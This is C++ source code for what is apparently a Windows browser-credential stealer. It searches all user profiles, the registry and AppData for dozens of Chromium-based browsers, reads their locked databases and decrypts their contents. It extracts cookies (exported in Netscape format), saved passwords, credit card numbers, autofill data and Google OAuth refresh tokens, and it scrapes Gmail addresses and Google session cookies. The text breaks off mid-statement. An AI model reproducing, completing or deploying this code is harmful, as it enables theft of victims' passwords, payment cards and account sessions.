#include "browser.h"
#include "minidb.h"
#include "minijson.h"
#include "inject.h"
#include "fhandle.h"
#include "../utils/crypto.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <ctime>
#include <map>

namespace fs = std::filesystem;

#pragma comment(lib, "advapi32.lib")

struct Keys {
    std::vector<uint8_t> v10;
    std::vector<uint8_t> v20;
    bool has10 = false;
    bool has20 = false;
};

static std::string Env(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}

static std::string Lower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}

static std::string Clean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
    }
    return s;
}

static std::string FmtTs(long long unix) {    if (unix <= 0) return "-";
    time_t t = (time_t)unix;
    struct tm* g = gmtime(&t);
    if (!g) return "-";
    char b[32];
    snprintf(b, sizeof(b), "%04d-%02d-%02d %02d:%02d:%02d", g->tm_year + 1900,
             g->tm_mon + 1, g->tm_mday, g->tm_hour, g->tm_min, g->tm_sec);
    return b;
}

static bool HasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}

struct PathEntry {
    const char* name;
    int scope;
    const char* rel;
};

static const PathEntry kPaths[] = {
    {"chrome", 0, "Google\\Chrome\\User Data"},
    {"chrome-beta", 0, "Google\\Chrome Beta\\User Data"},
    {"chrome-dev", 0, "Google\\Chrome Dev\\User Data"},
    {"chrome-sxs", 0, "Google\\Chrome SxS\\User Data"},
    {"edge", 0, "Microsoft\\Edge\\User Data"},
    {"edge-beta", 0, "Microsoft\\Edge Beta\\User Data"},
    {"edge-dev", 0, "Microsoft\\Edge Dev\\User Data"},
    {"brave", 0, "BraveSoftware\\Brave-Browser\\User Data"},
    {"brave-beta", 0, "BraveSoftware\\Brave-Browser-Beta\\User Data"},
    {"brave-nightly", 0, "BraveSoftware\\Brave-Browser-Nightly\\User Data"},
    {"vivaldi", 0, "Vivaldi\\User Data"},
    {"yandex", 0, "Yandex\\YandexBrowser\\User Data"},
    {"opera", 1, "Opera Software\\Opera Stable"},
    {"opera-gx", 1, "Opera Software\\Opera GX Stable"},
    {"opera-beta", 1, "Opera Software\\Opera Next"},
    {"opera-developer", 1, "Opera Software\\Opera Developer"},
    {"iridium", 0, "Iridium\\User Data"},
    {"chromium", 0, "Chromium\\User Data"},
    {"slimjet", 0, "Slimjet\\User Data"},
    {"epic", 0, "Epic Privacy Browser\\User Data"},
    {"amigo", 0, "Amigo\\User Data"},
    {"torch", 0, "Torch\\User Data"},
    {"kometa", 0, "Kometa\\User Data"},
    {"orbitum", 0, "Orbitum\\User Data"},
    {"cent", 0, "CentBrowser\\User Data"},
    {"7star", 0, "7Star\\7Star\\User Data"},
    {"sputnik", 0, "Sputnik\\Sputnik\\User Data"},
    {"uran", 0, "uCozMedia\\Uran\\User Data"},
    {"coccoc", 0, "CocCoc\\Browser\\User Data"},
    {"superbird", 0, "Superbird\\User Data"},
    {"dragon", 0, "Comodo\\Dragon\\User Data"},
    {"whale", 0, "Naver\\Naver Whale\\User Data"},
    {"avast", 0, "AVAST Software\\Browser\\User Data"},
    {"avg", 0, "AVG\\Browser\\User Data"},
    {"ccleaner", 0, "CCleaner\\CCleaner Browser\\User Data"},
    {"ghostery", 0, "Ghostery\\User Data"},
    {"helium", 0, "imput\\Helium\\User Data"},
    {"arc", 0, "Arc\\User Data"},
    {"sidekick", 0, "Sidekick\\User Data"},
    {"opera-crypto", 1, "Opera Software\\Opera Crypto Stable"},
    {"opera-air", 1, "Opera Software\\Opera Air Stable"},
    {"maxthon", 0, "Maxthon\\User Data"},
    {"qqbrowser", 0, "Tencent\\QQBrowser\\User Data"},
    {"360chrome", 0, "360Chrome\\Chrome\\User Data"},
    {"sogou", 0, "Sogou\\User Data"},
    {"thorium", 0, "Thorium\\User Data"},
    {"comet", 0, "Perplexity\\Comet\\User Data"},
    {"dia", 0, "Dia\\User Data"},
};

static void UserRoots(std::vector<std::string>& locals, std::vector<std::string>& roams) {
    std::string cl = Env(L"LOCALAPPDATA");
    std::string cr = Env(L"APPDATA");
    if (!cl.empty()) locals.push_back(cl);
    if (!cr.empty()) roams.push_back(cr);
    std::error_code ec;
    fs::directory_iterator it("C:\\Users", ec);
    if (ec) return;
    for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_directory(ec2) || ec2) continue;
        std::string n = e.path().filename().string();
        std::string nl = Lower(n);
        if (nl == "public" || nl == "default" || nl == "default user"
            || nl == "all users" || nl.empty())
            continue;
        std::string l = e.path().string() + "\\AppData\\Local";
        std::string r = e.path().string() + "\\AppData\\Roaming";
        std::error_code ec3;
        if (fs::is_directory(l, ec3)) locals.push_back(l);
        if (fs::is_directory(r, ec3)) roams.push_back(r);
    }
    std::sort(locals.begin(), locals.end());
    locals.erase(std::unique(locals.begin(), locals.end()), locals.end());
    std::sort(roams.begin(), roams.end());
    roams.erase(std::unique(roams.begin(), roams.end()), roams.end());
}

static void AddFound(std::vector<std::pair<std::string, std::string>>& found,
                     const std::string& name, const std::string& path) {
    std::string lp = Lower(path);
    for (auto& kv : found) {
        if (Lower(kv.second) == lp) return;
    }
    std::string key = name;
    bool clash = false;
    for (auto& kv : found) {
        if (kv.first == key) {
            clash = true;
            break;
        }
    }
    if (clash) key += "_" + std::to_string(found.size());
    found.emplace_back(key, path);
}

static std::string RegStr(HKEY root, const std::wstring& sub, const wchar_t* val) {
    HKEY h;
    std::string out;
    if (RegOpenKeyExW(root, sub.c_str(), 0, KEY_READ, &h) == ERROR_SUCCESS) {
        wchar_t b[1024];
        DWORD cb = sizeof(b), t = 0;
        if (RegQueryValueExW(h, val, nullptr, &t, (LPBYTE)b, &cb) == ERROR_SUCCESS
            && (t == REG_SZ || t == REG_EXPAND_SZ))
            out = WideToUtf8(std::wstring(b, cb / 2));
        RegCloseKey(h);
    }
    size_t z = out.find((char)0);
    if (z != std::string::npos) out.resize(z);
    return out;
}

static void ScanRegistry(std::vector<std::pair<std::string, std::string>>& found) {
    HKEY hives[] = {HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, HKEY_LOCAL_MACHINE};
    const wchar_t* bases[] = {L"Software", L"Software", L"Software\\WOW6432Node"};
    for (int hi = 0; hi < 3; hi++) {
        HKEY bk;
        if (RegOpenKeyExW(hives[hi], bases[hi], 0, KEY_READ, &bk) != ERROR_SUCCESS) continue;
        DWORD nv = 0;
        if (RegQueryInfoKeyW(bk, nullptr, nullptr, nullptr, &nv, nullptr, nullptr,
                             nullptr, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS) {
            RegCloseKey(bk);
            continue;
        }
        for (DWORD i = 0; i < nv; i++) {
            wchar_t vendor[256];
            DWORD vl = 256;
            if (RegEnumKeyExW(bk, i, vendor, &vl, nullptr, nullptr, nullptr, nullptr)
                != ERROR_SUCCESS)
                continue;
            HKEY vk;
            if (RegOpenKeyExW(bk, vendor, 0, KEY_READ, &vk) != ERROR_SUCCESS) continue;
            DWORD np = 0;
            if (RegQueryInfoKeyW(vk, nullptr, nullptr, nullptr, &np, nullptr, nullptr,
                                 nullptr, nullptr, nullptr, nullptr, nullptr)
                == ERROR_SUCCESS) {
                for (DWORD j = 0; j < np; j++) {
                    wchar_t prod[256];
                    DWORD pl = 256;
                    if (RegEnumKeyExW(vk, j, prod, &pl, nullptr, nullptr, nullptr,
                                      nullptr) != ERROR_SUCCESS)
                        continue;
                    std::wstring sub = std::wstring(bases[hi]) + L"\\" + vendor + L"\\" + prod;
                    std::string ud = RegStr(hives[hi], sub, L"UserDataDir");
                    if (!ud.empty() && HasFile(ud + "\\Local State")) {
                        std::string key = "reg-" + Lower(WideToUtf8(vendor)) + "-"
                                        + Lower(WideToUtf8(prod));
                        if (key.size() > 48) key.resize(48);
                        AddFound(found, key, ud);
                    }
            }
            RegCloseKey(vk);
        }
        RegCloseKey(bk);
    }
}
}

// Apps Electron/no-navegador que tambien traen "Local State" y ensucian el log
// (scan-spotify, scan-code, scan-discord, ...). Comparacion exacta en minusculas,
// salvo discord* que cubre "discord" y "discord-token-client".
static bool ScanDenied(const std::string& lowerName) {
    if (lowerName == "code" || lowerName == "code - insiders" || lowerName == "cursor"
        || lowerName == "windsurf" || lowerName == "slack" || lowerName == "spotify"
        || lowerName == "exodus" || lowerName == "gemini" || lowerName == "lunarclient"
        || lowerName == "xillen-stealer-builder" || lowerName == "intel-checker-v2"
        || lowerName == "microsoft teams" || lowerName == "teams" || lowerName == "figma"
        || lowerName == "postman" || lowerName == "notion" || lowerName == "obsidian"
        || lowerName == "twitch" || lowerName == "zoom" || lowerName == "skype"
        || lowerName == "telegram desktop" || lowerName == "whatsapp" || lowerName == "signal"
        || lowerName == "steam" || lowerName == "github desktop" || lowerName == "atom")
        return true;
    if (lowerName.rfind("discord", 0) == 0) return true;
    if (lowerName.find("lunarclient") != std::string::npos) return true;
    if (lowerName.find("xillen") != std::string::npos) return true;
    if (lowerName.find("intel-checker") != std::string::npos) return true;
    if (lowerName.find("spotify") != std::string::npos) return true;
    if (lowerName.find("exodus") != std::string::npos) return true;
    return false;
}

static void ScanFilesystem(const std::vector<std::string>& roots,
                           std::vector<std::pair<std::string, std::string>>& found) {
    for (auto& r : roots) {
        std::error_code ec;
        fs::directory_iterator it(r, ec);
        if (ec) continue;
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2) || ec2) continue;
            std::string base = e.path().string();
            std::string n = Lower(e.path().filename().string());
            if (ScanDenied(n)) continue;
            if (HasFile(base + "\\Local State"))
                AddFound(found, "scan-" + n, base);
            else if (HasFile(base + "\\User Data\\Local State"))
                AddFound(found, "scan-" + n, base + "\\User Data");
        }
    }
}

static std::vector<std::pair<std::string, std::string>> Discover() {
    std::vector<std::pair<std::string, std::string>> found;
    std::vector<std::string> locals, roams;
    UserRoots(locals, roams);
    for (auto& l : locals) {
        for (auto& e : kPaths) {
            if (e.scope != 0) continue;
            std::string full = l + "\\" + e.rel;
            if (HasFile(full + "\\Local State")) AddFound(found, e.name, full);
        }
    }
    for (auto& r : roams) {
        for (auto& e : kPaths) {
            if (e.scope != 1) continue;
            std::string full = r + "\\" + e.rel;
            if (HasFile(full + "\\Local State")) AddFound(found, e.name, full);
        }
    }
    ScanRegistry(found);
    ScanFilesystem(locals, found);
    ScanFilesystem(roams, found);
    return found;
}

static std::string CookieDb(const std::string& profile) {
    if (HasFile(profile + "\\Network\\Cookies")) return profile + "\\Network\\Cookies";
    if (HasFile(profile + "\\Cookies")) return profile + "\\Cookies";
    return {};
}

static std::vector<std::string> Profiles(const std::string& base) {
    std::vector<std::string> o;
    std::error_code ec;
    fs::directory_iterator it(base, ec);
    if (!ec) {
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2) || ec2) continue;
            std::string n = e.path().filename().string();
            if (n == "Default" || n == "Guest Profile" || n == "System Profile"
                || n.rfind("Profile ", 0) == 0)
                o.push_back(e.path().string());
            else if (HasFile(e.path().string() + "\\Cookies")
                     || HasFile(e.path().string() + "\\Network\\Cookies"))
                o.push_back(e.path().string());
        }
    }
    if (o.empty() && !CookieDb(base).empty()) o.push_back(base);
    if (o.empty()) o.push_back(base + "\\Default");
    return o;
}

static std::string LoginDb(const std::string& profile) {
    if (HasFile(profile + "\\Login Data")) return profile + "\\Login Data";
    if (HasFile(profile + "\\Network\\Login Data")) return profile + "\\Network\\Login Data";
    return {};
}

static bool OpenDb(const std::string& db, const std::vector<DWORD>& pids, MiniDb& d) {
    if (d.open(db)) return true;
    if (pids.empty()) return false;
    std::vector<uint8_t> buf;
    if (!ReadLockedFile(pids, db, buf)) return false;
    return d.openMem(buf);
}

static bool DecVal(const std::vector<uint8_t>& blob, const Keys& k, std::string& out) {
    out.clear();
    bool v10b = blob.size() >= 3 && blob[0] == 'v' && blob[1] == '1' && blob[2] == '0';
    bool v20b = blob.size() >= 3 && blob[0] == 'v' && blob[1] == '2' && blob[2] == '0';
    bool vx = v10b || v20b;
    if (!vx && DpapiDecryptBlob(blob, out) && !out.empty()) return true;
    if (vx && k.has10 && AesGcmDecrypt(k.v10, blob, out) && !out.empty()) return true;
    if (vx && k.has20 && AesGcmDecrypt(k.v20, blob, out) && !out.empty()) return true;
    return false;
}

static std::string CellText(const Cell& c) {
    if (c.k == 3) return c.t;
    if (c.k == 1) return std::to_string(c.i);
    if (c.k == 2) {
        char b[32];
        snprintf(b, sizeof(b), "%f", c.f);
        return b;
    }
    return {};
}

static long long CellInt(const Cell& c) {
    return c.k == 1 ? c.i : 0;
}

static std::vector<uint8_t> CellBlob(const Cell& c) {
    if (c.k == 4) return c.b;
    if (c.k == 3) return std::vector<uint8_t>(c.t.begin(), c.t.end());
    return {};
}

static const long long kChromeEpoch = 11644473600LL;

static bool TextSafe(const std::string& s) {
    size_t i = 0, n = s.size();
    while (i < n) {
        unsigned char c = s[i];
        if (c < 0x20 || c == 0x7F) return false;
        if (c < 0x80) {
            i++;
            continue;
        }
        size_t need;
        uint32_t mn;
        if ((c & 0xE0) == 0xC0) {
            need = 1;
            mn = 0x80;
        } else if ((c & 0xF0) == 0xE0) {
            need = 2;
            mn = 0x800;
        } else if ((c & 0xF8) == 0xF0) {
            need = 3;
            mn = 0x10000;
        } else {
            return false;
        }
        if (i + need >= n) return false;
        uint32_t cp = c & (0xFFu >> (need + 2));
        for (size_t k = 1; k <= need; k++) {
            unsigned char d = s[i + k];
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if (cp < mn || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += 1 + need;
    }
    return true;
}

static void ExtractCookies(const std::string& profile, const Keys& k,
                           const std::vector<DWORD>& pids, std::string& out, long& n,
                           long& nskip) {
    std::string db = CookieDb(profile);
    if (db.empty()) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::string> all;
    if (!d.columns("cookies", all)) return;
    std::vector<std::string> sel = {"host_key", "name", "encrypted_value"};
    const char* opt[] = {"path", "expires_utc", "is_secure", "is_httponly"};
    std::vector<std::string> present;
    for (auto o : opt) {
        for (auto& c : all) {
            if (Lower(c) == o) {
                sel.push_back(c);
                present.push_back(o);
                break;
            }
        }
    }
    std::vector<std::vector<Cell>> rows;
    if (!d.select("cookies", sel, rows)) return;
    for (auto& r : rows) {
        std::vector<uint8_t> enc = CellBlob(r[2]);
        if (enc.empty()) continue;
        std::string val;
        if (!DecVal(enc, k, val)) continue;
        std::string host = Clean(CellText(r[0]));
        std::string name = Clean(CellText(r[1]));
        val = Clean(val);
        if (host.empty() || name.empty() || val.empty()) continue;
        if (!TextSafe(host) || !TextSafe(name)) {
            nskip++;
            continue;
        }
        if (!TextSafe(val) && val.size() > 32) {
            std::string suf = val.substr(32);
            if (!suf.empty() && TextSafe(suf)) val = suf;
        }
        if (!TextSafe(val)) {
            nskip++;
            continue;
        }
        std::string path = "/";
        long long exp = 0;
        bool sec = true;
        bool http = false;
        for (size_t i = 0; i < present.size(); i++) {
            const Cell& c = r[3 + i];
            if (present[i] == "path") {
                std::string p = CellText(c);
                if (!p.empty()) path = p;
            } else if (present[i] == "expires_utc") {
                long long e = CellInt(c);
                if (e > 0) exp = e / 1000000LL - kChromeEpoch;
            } else if (present[i] == "is_secure") {
                sec = CellInt(c) != 0;
            } else if (present[i] == "is_httponly") {
                http = CellInt(c) != 0;
            }
        }
        if (exp <= 0) exp = (long long)time(nullptr) + 31536000LL;
        out += http ? "#HttpOnly_" : "";
        out += host;
        out += '\t';
        out += (!host.empty() && host[0] == '.') ? "TRUE" : "FALSE";
        out += '\t';
        out += path;
        out += '\t';
        out += sec ? "TRUE" : "FALSE";
        out += '\t';
        out += std::to_string(exp);
        out += '\t';
        out += name;
        out += '\t';
        out += val;
        out += '\n';
        n++;
    }
}

static void ExtractPasswords(const std::string& profile, const Keys& k,
                             const std::string& bname, const std::vector<DWORD>& pids,
                             std::string& out, long& n) {
    std::string db = LoginDb(profile);
    if (db.empty()) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("logins", {"origin_url", "username_value", "password_value"}, rows)) return;
    for (auto& r : rows) {
        std::string user = Clean(CellText(r[1]));
        std::vector<uint8_t> enc = CellBlob(r[2]);
        if (user.empty() || enc.empty()) continue;
        std::string pw;
        if (!DecVal(enc, k, pw)) continue;
        out += "[" + bname + "] " + Clean(CellText(r[0])) + " | " + user + " | " + Clean(pw) + "\n";
        n++;
    }
}

static void ExtractCards(const std::string& profile, const Keys& k,
                         const std::vector<DWORD>& pids, std::string& out, long& n) {
    std::string db = profile + "\\Web Data";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("credit_cards", {"name_on_card", "expiration_month", "expiration_year",
                                   "card_number_encrypted", "origin"},
                  rows))
        return;
    for (auto& r : rows) {
        std::string name = Clean(CellText(r[0]));
        std::vector<uint8_t> enc = CellBlob(r[3]);
        std::string num;
        if (!enc.empty()) DecVal(enc, k, num);
        num = Clean(num);
        if (num.empty() && name.empty()) continue;
        out += name + " | " + num + " | " + CellText(r[1]) + "/" + CellText(r[2]) + " | "
             + Clean(CellText(r[4])) + "\n";
        n++;
    }
}

struct AutoRow {
    std::string field;
    std::string value;
    long long count;
};

static void ExtractAutofill(const std::string& profile, const std::vector<DWORD>& pids,
                            std::string& out, long& n) {
    std::string db = profile + "\\Web Data";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("autofill", {"name", "value", "count"}, rows)) return;
    std::vector<AutoRow> v;
    for (auto& r : rows) {
        std::string f = Clean(CellText(r[0]));
        std::string val = Clean(CellText(r[1]));
        if (f.empty() || val.empty()) continue;
        v.push_back({f, val, CellInt(r[2])});
    }
    std::sort(v.begin(), v.end(), [](const AutoRow& a, const AutoRow& b) {
        return a.count > b.count;
    });
    for (size_t i = 0; i < v.size() && i < 1000; i++) {
        out += v[i].field + " = " + v[i].value + " (x" + std::to_string(v[i].count) + ")\n";
        n++;
    }
}

static void LoadGoogleEmailMap(const std::string& profile,
                                std::map<std::string, std::string>& m) {
    m.clear();
    std::string f = profile + "\\Preferences";
    if (!HasFile(f)) return;
    std::ifstream in(f, std::ios::binary);
    if (!in) return;
    std::string body((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    if (body.empty() || body.size() > 8 * 1024 * 1024) return;
    J root;
    if (!JParse(body, root)) return;
    const J* arr = JGet(root, "account_info");
    if (!arr || arr->t != 5) return;
    for (auto& e : arr->a) {
        if (e.t != 6) continue;
        const J* je = JGet(e, "email");
        std::string email = (je && je->t == 4) ? Clean(je->s) : std::string();
        if (email.empty()) continue;
        const J* ja = JGet(e, "account_id");
        const J* jg = JGet(e, "gaia");
        if (ja && ja->t == 4 && !ja->s.empty()) m[Clean(ja->s)] = email;
        if (jg && jg->t == 4 && !jg->s.empty()) m[Clean(jg->s)] = email;
        // account_id numerico a veces viene como numero en JSON viejo
        if (ja && ja->t == 3) m[std::to_string((long long)ja->n)] = email;
        if (jg && jg->t == 3) m[std::to_string((long long)jg->n)] = email;
    }
}

static void ExtractGoogleTokens(const std::string& profile, const Keys& k,
                                 const std::string& bname,
                                 const std::vector<DWORD>& pids,
                                 std::string& out, long& n) {
    std::string db = profile + "\\Web Data";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::string> all;
    if (!d.columns("token_service", all)) return;
    std::string cSvc, cAcc, cTok;
    for (auto& c : all) {
        std::string l = Lower(c);
        if (l == "service" && cSvc.empty()) cSvc = c;
        else if (l == "account_id" && cAcc.empty()) cAcc = c;
        else if ((l == "refresh_token" || l == "token" || l == "refresh_token_encrypted"
                  || l == "encrypted_token" || l == "token_encrypted")
                 && cTok.empty())
            cTok = c;
    }
    if (cTok.empty()) return;
    std::vector<std::string> sel;
    int pSvc = -1, pAcc = -1, pTok = -1;
    if (!cSvc.empty()) {
        pSvc = (int)sel.size();
        sel.push_back(cSvc);
    }
    if (!cAcc.empty()) {
        pAcc = (int)sel.size();
        sel.push_back(cAcc);
    }
    pTok = (int)sel.size();
    sel.push_back(cTok);
    std::vector<std::vector<Cell>> rows;
    if (!d.select("token_service", sel, rows)) return;

    std::map<std::string, std::string> emails;
    LoadGoogleEmailMap(profile, emails);

    std::string profName;
    try {
        profName = fs::path(profile).filename().string();
    } catch (...) {
        profName.clear();
    }
    if (profName.empty()) profName = "Default";
    std::string tag = "[" + bname + ":" + profName + "] ";

    for (auto& r : rows) {
        std::string svc = (pSvc >= 0) ? Clean(CellText(r[pSvc])) : "";
        std::string acc = (pAcc >= 0) ? Clean(CellText(r[pAcc])) : "";
        // Esquema nuevo (Chrome 2024+): sin columna account_id, el id va en
        // service="AccountId-<gaia>". Derivarlo para mapear email.
        if (acc.empty() && svc.rfind("AccountId-", 0) == 0)
            acc = svc.substr(10);
        std::vector<uint8_t> enc = CellBlob(r[pTok]);
        if (enc.empty()) continue;
        std::string tok;
        if (!DecVal(enc, k, tok)) continue;
        tok = Clean(tok);
        if (tok.size() < 10) continue;
        if (!TextSafe(tok)) continue;
        if (svc.empty()) svc = "-";
        if (acc.empty()) acc = "-";
        auto it = emails.find(acc);
        std::string accOut = (it != emails.end()) ? (it->second + " [" + acc + "]") : acc;
        // dedup por token (misma cuenta en varios perfiles)
        if (!out.empty() && out.find(tok) != std::string::npos) continue;
        out += tag + svc + " | " + accOut + " | " + tok + "\n";
        n++;
        if (n >= 500) break;
    }
}

static bool IsEmailChar(char c) {
    return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
           (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '%' ||
           c == '+' || c == '-';
}

// Emails en binario leveldb: gmail/googlemail directos, otros dominios solo
// con 'google'/'gmail'/'account' a ±200 bytes (evita basura de extensiones).
static void ScanEmailsInText(const std::string& c, const std::string& src,
                              std::map<std::string, std::string>& found,
                              bool anyDomain) {
    size_t n = c.size();
    for (size_t i = 0; i < n; i++) {
        if (c[i] != '@' || i == 0 || i + 3 >= n) continue;
        size_t a = i;
        while (a > 0 && IsEmailChar(c[a - 1]) && (i - a) < 65) a--;
        if (a >= i) continue;
        size_t b = i + 1;
        while (b < n && (IsEmailChar(c[b]) || c[b] == '.') && (b - i) < 256) b++;
        while (b > i + 1 && c[b - 1] == '.') b--;
        std::string dom = c.substr(i + 1, b - (i + 1));
        size_t dot = dom.rfind('.');
        if (dot == std::string::npos || dom.size() - dot < 3) continue;
        if (c[a] == '.' || c[a] == '-' || c[a] == '_') continue;
        // TLD: solo letras, 2-24 (mata "661224658.7998" y binario)
        std::string tld = dom.substr(dot + 1);
        if (tld.size() < 2 || tld.size() > 24) continue;
        bool tldOk = true;
        for (char tc : tld) {
            if (!((tc >= 'A' && tc <= 'Z') || (tc >= 'a' && tc <= 'z'))) {
                tldOk = false;
                break;
            }
        }
        if (!tldOk) continue;
        std::string email = c.substr(a, b - a);
        if (email.size() > 254) continue;
        std::string key = Lower(email);
        if (found.count(key)) continue;
        std::string dl = Lower(dom);
        bool gmail = (dl == "gmail.com" || dl == "googlemail.com");
        // DBs compartidas (Local/Session Storage mezclan todos los origenes):
        // solo gmail. Los directorios IndexedDB ya van acotados por origen
        // google (anyDomain), ahi vale cualquier dominio (Workspace propios).
        if (!gmail && !anyDomain) continue;
        if (found.size() >= 200) return;
        found[key] = src;
    }
}

static void ScanGoogleLevelDb(const std::string& dir, const std::vector<DWORD>& pids,
                               std::map<std::string, std::string>& found,
                               const std::string& src, uint64_t& budget,
                               bool anyDomain = false) {
    std::error_code ec;
    fs::directory_iterator it(dir, ec);
    if (ec) return;
    for (auto& e : it) {
        if (found.size() >= 200 || budget == 0) return;
        std::error_code ec2;
        if (!e.is_regular_file(ec2) || ec2) continue;
        std::string ext = Lower(e.path().extension().string());
        if (ext != ".ldb" && ext != ".log") continue;
        std::error_code ec3;
        auto sz = fs::file_size(e.path(), ec3);
        if (ec3 || sz == 0 || sz > 16 * 1024 * 1024) continue;
        if ((uint64_t)sz > budget) continue;
        std::string c;
        bool have = false;
        {
            std::ifstream f(e.path(), std::ios::binary);
            if (f) {
                c.assign((std::istreambuf_iterator<char>(f)),
                         std::istreambuf_iterator<char>());
                have = !c.empty();
            }
        }
        if (!have && !pids.empty()) {
            std::vector<uint8_t> buf;
            if (ReadLockedFile(pids, e.path().string(), buf) && !buf.empty()) {
                c.assign(buf.begin(), buf.end());
                have = true;
            }
        }
        if (!have) continue;
        budget -= (uint64_t)c.size();
        ScanEmailsInText(c, src, found, anyDomain);
    }
}

// Sesiones Google a nivel sitio (multi-login Gmail): emails en leveldb +
// slots mail.google.com/mail/u/N en History + account_info de Sync.
static void ExtractGoogleSessions(const std::string& profile, const std::string& bname,
                                   const std::vector<DWORD>& pids,
                                   std::string& out, long& nAcc) {
    std::map<std::string, std::string> found;
    uint64_t budget = 64 * 1024 * 1024;
    ScanGoogleLevelDb(profile + "\\Local Storage\\leveldb", pids, found, "localstorage",
                       budget);
    ScanGoogleLevelDb(profile + "\\Session Storage", pids, found, "session", budget);
    // IndexedDB de Google (mail/accounts/drive/docs): mismo formato leveldb.
    {
        const char* kGoogleIdb[] = {
            "https_mail.google.com",      "https_accounts.google.com",
            "https_drive.google.com",     "https_docs.google.com",
            "https_calendar.google.com",  "https_photos.google.com",
            "https_contacts.google.com",  "https_myaccount.google.com",
            "https_www.google.com",
        };
        std::string idb = profile + "\\IndexedDB";
        std::error_code ecIdb;
        fs::directory_iterator itIdb(idb, ecIdb);
        if (!ecIdb) {
            for (auto& e : itIdb) {
                if (found.size() >= 200 || budget == 0) break;
                std::error_code ec2;
                if (!e.is_directory(ec2) || ec2) continue;
                std::string dn = Lower(e.path().filename().string());
                bool want = false;
                for (auto g : kGoogleIdb) {
                    if (dn.rfind(g, 0) == 0) {
                        want = true;
                        break;
                    }
                }
                if (!want) continue;
                std::error_code ec3;
                fs::directory_iterator itLv(e.path(), ec3);
                if (ec3) continue;
                for (auto& lv : itLv) {
                    std::error_code ec4;
                    if (!lv.is_directory(ec4) || ec4) continue;
                    std::string lvn = Lower(lv.path().filename().string());
                    if (lvn.size() < 18
                        || lvn.compare(lvn.size() - 18, 18, ".indexeddb.leveldb") != 0)
                        continue;
                    ScanGoogleLevelDb(lv.path().string(), pids, found, "indexeddb",
                                       budget, true);
                }
            }
        }
    }

    std::string profName;
    try {
        profName = fs::path(profile).filename().string();
    } catch (...) {
        profName.clear();
    }
    if (profName.empty()) profName = "Default";
    std::string tag = "[" + bname + ":" + profName + "] ";

    // Sync (si existe) primero
    std::map<std::string, std::string> sync;
    LoadGoogleEmailMap(profile, sync);
    for (auto& kv : sync) {
        if (out.find(kv.second) != std::string::npos) continue;
        out += tag + kv.second + " [sync:" + kv.first + "]\n";
        nAcc++;
    }
    for (auto& kv : found) {
        if (!out.empty() && out.find(kv.first) != std::string::npos) continue;
        out += tag + kv.first + " [" + kv.second + "]\n";
        nAcc++;
        if (nAcc >= 200) break;
    }

    // Slots multi-login: max N en mail.google.com/mail/u/N
    std::string db = profile + "\\History";
    if (HasFile(db)) {
        MiniDb d;
        if (OpenDb(db, pids, d)) {
            std::vector<std::vector<Cell>> rows;
            if (d.select("urls", {"url"}, rows)) {
                int mx = -1;
                for (auto& r : rows) {
                    const std::string& u = r[0].t;
                    if (r[0].k != 3) continue;
                    size_t q = 0;
                    while ((q = u.find("/mail/u/", q)) != std::string::npos) {
                        size_t s = q + 8;
                        int v = 0;
                        bool any = false;
                        while (s < u.size() && u[s] >= '0' && u[s] <= '9') {
                            v = v * 10 + (u[s] - '0');
                            any = true;
                            s++;
                        }
                        if (any && v >= 0 && v < 32 && v > mx) mx = v;
                        q = s;
                    }
                }
                if (mx >= 0)
                    out += tag + "gmail_slots=" + std::to_string(mx + 1)
                         + " (mail.google.com/u/0..u/" + std::to_string(mx) + ")\n";
            }
        }
    }
}

// Subset de cookies ya extraidas: solo hosts google + flags de sesion.
static void BuildGoogleCookies(BrowserData& it) {
    it.google_cookies.clear();
    it.google_ckflags.clear();
    it.ngoogle_ck = 0;
    bool sid = false, hsid = false, ssid = false, sapisid = false, apisid = false;
    size_t p = 0;
    while (p < it.cookies.size()) {
        size_t eol = it.cookies.find('\n', p);
        std::string ln = it.cookies.substr(p, (eol == std::string::npos) ? eol : eol - p);
        bool emit = false;
        if (!ln.empty() && ln[0] != '#') {
            std::string body = ln;
            const char* kH = "#HttpOnly_";
            if (body.rfind(kH, 0) == 0) body = body.substr(10);
            size_t t1 = body.find('\t');
            std::string host = (t1 == std::string::npos) ? body : body.substr(0, t1);
            if (Lower(host).find("google") != std::string::npos) {
                emit = true;
                it.ngoogle_ck++;
                size_t last = body.rfind('\t');
                if (last != std::string::npos && last > 0) {
                    size_t prev = body.rfind('\t', last - 1);
                    std::string nm = (prev == std::string::npos)
                                         ? ""
                                         : body.substr(prev + 1, last - prev - 1);
                    if (nm == "SID") sid = true;
                    else if (nm == "HSID") hsid = true;
                    else if (nm == "SSID") ssid = true;
                    else if (nm == "SAPISID") sapisid = true;
                    else if (nm == "APISID") apisid = true;
                }
            }
        }
        if (emit) it.google_cookies += ln + "\n";
        if (eol == std::string::npos) break;
        p = eol + 1;
    }
    it.google_ckflags = std::string("SID=") + (sid ? "1" : "0") + " HSID="
